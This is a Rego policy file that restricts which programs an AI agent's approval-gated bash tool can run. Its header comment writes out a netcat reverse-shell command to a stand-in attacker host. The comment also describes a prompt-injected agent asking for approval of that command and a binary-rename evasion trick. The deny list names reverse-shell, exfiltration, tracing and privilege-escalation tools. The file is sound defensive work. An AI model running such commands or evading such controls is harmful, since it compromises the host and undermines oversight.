# openclaw/bundles/openclaw/policies/exec_allowlist.rego
# =====================================================================
# What this policy says, in one line:
#   "OpenCLAW's bash tool can run common shell utilities. It cannot
#    spawn networking tools, debuggers, or anything that screams
#    lateral-movement."
#
# What it buys you:
#   OpenCLAW ships an approval-gated bash tool — the user clicks
#   `approve` before any agent-requested command runs. That's a fine
#   trust gate for normal use, but a demo audience watching a
#   prompt-injected "approve this command to fix the bug" lecture
#   gets bored fast. With this kernel-level second wall, even an
#   approved `nc -e /bin/sh attacker.com 4444` is killed at execve
#   before main() ever runs.
#
# How Aegis enforces it (two layers):
#   1. allowed_tools (proxy L3): documents intent. Proxy evaluates
#      every planned exec against this list before forwarding.
#   2. denied_tools (kernel BPF-LSM bprm_check): the FINAL word. On
#      every execve, bprm_check_security reads bprm->file's basename,
#      hashes it, and checks the EXEC_DENYLIST map. Match → -EPERM
#      and the process never reaches main().
#
# Why both lists?
#   The proxy list catches policy violations with friendly errors and
#   a capability-gate ledger row. The kernel list catches everything
#   else — including renaming /usr/bin/nc to /tmp/innocent.bin and
#   exec'ing that. The kernel hashes basenames, so renames don't
#   help.
#
# Remove this file and:
#   · the agent's bash tool runs anything on the container PATH
#   · `Agent runs nc reverse shell` scenario succeeds (after one
#     approve click)
#
# Re-add with:
#   bash deploy/register-bundle.sh
#
# Note on demo UX: bprm_check fires on NEW process spawns. The
# OpenCLAW Node process is already running when the file is removed,
# so it keeps working. Only subprocess spawns from the bash tool are
# affected — by design.

package aegis.security.openclaw_exec

import rego.v1

# Binaries the agent's container is allowed to execve. Intentionally
# minimal — enough for OpenCLAW itself (node), shell utilities for the
# bash tool, MCP server processes (npx → node), and basic debugging.
allowed_tools := {
	# OpenCLAW runtime + npx-spawned MCP servers
	"/usr/bin/node",
	"/usr/local/bin/node",
	"/usr/bin/npx",
	"/usr/local/bin/npx",
	"/usr/bin/npm",
	"/usr/local/bin/npm",
	# Shell + core utilities (for the bash tool)
	"/bin/bash",
	"/usr/bin/bash",
	"/bin/sh",
	"/usr/bin/sh",
	"/bin/ls",
	"/usr/bin/ls",
	"/bin/cat",
	"/usr/bin/cat",
	"/usr/bin/head",
	"/usr/bin/tail",
	"/usr/bin/grep",
	"/usr/bin/sed",
	"/usr/bin/awk",
	"/usr/bin/jq",
	# Git (for the agent reading READMEs / cloning into workspace)
	"/usr/bin/git",
	# Python — some MCP servers shell into python
	"/usr/bin/python3",
	"/usr/local/bin/python3",
}

# Explicit kill list propagated to the kernel EXEC_DENYLIST map. The
# CP extracts this on every /api/v1/opa/policies upsert and PUTs
# (agent_id, basename) pairs into the enforcer's admin UDS. We list
# basenames — the LSM hashes bprm->file's dentry name, so
# /usr/bin/nmap and /usr/sbin/nmap collapse to a single "nmap" in the
# kernel map.
denied_tools := {
	# Networking / recon — classic lateral-movement & reverse-shell tools
	"nmap",       # port/service enumeration
	"nc",         # netcat — reverse shell / port probe
	"ncat",       # nmap-ncat variant
	"socat",      # generalised relay
	"ssh",        # lateral movement
	"scp",        # data exfil via SSH
	"rsync",      # data exfil
	"ftp",        # legacy exfil
	"sftp",       # SSH-FTP exfil
	"telnet",     # legacy clear-text
	"wget",       # OOB HTTP — fetch MCP is the sanctioned path
	# Tracing / inspection — could leak secrets or aid escape
	"tcpdump",    # packet capture
	"strace",     # syscall tracing — could reveal API keys
	"ltrace",
	"gdb",        # arbitrary process inspection
	"perf",
	# Privilege escalation hints
	"sudo",
	"doas",
	"su",
	# Crypto / mining (irrelevant for this agent, common smash-and-grab)
	"openssl",    # shell-side TLS — fetch MCP / node should be the path
	"xmrig",
}

deny if {
	input.event == "execve"
	not input.binary_path in allowed_tools
}
